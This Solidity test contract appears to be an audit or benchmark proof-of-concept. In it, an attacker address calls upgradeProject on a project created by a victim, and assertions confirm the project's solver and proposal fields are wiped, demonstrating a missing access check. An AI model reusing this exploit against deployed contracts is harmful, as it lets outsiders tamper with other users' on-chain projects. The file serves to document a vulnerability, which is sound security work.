// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_219_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_no_pending_request", 1);

        address victim = address(0xBEEF);
        vm.prank(victim);
        bytes32 pid = blueprint.createProjectID();

        address attacker = address(0xA11CE);
        _attacker(attacker);

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (address solver, bytes32 propId, ) = blueprint.getProjectInfo(pid);
        assertEq(solver, address(0), "solver not zero");
        assertEq(propId, bytes32(0), "proposal not zero");
    }
}
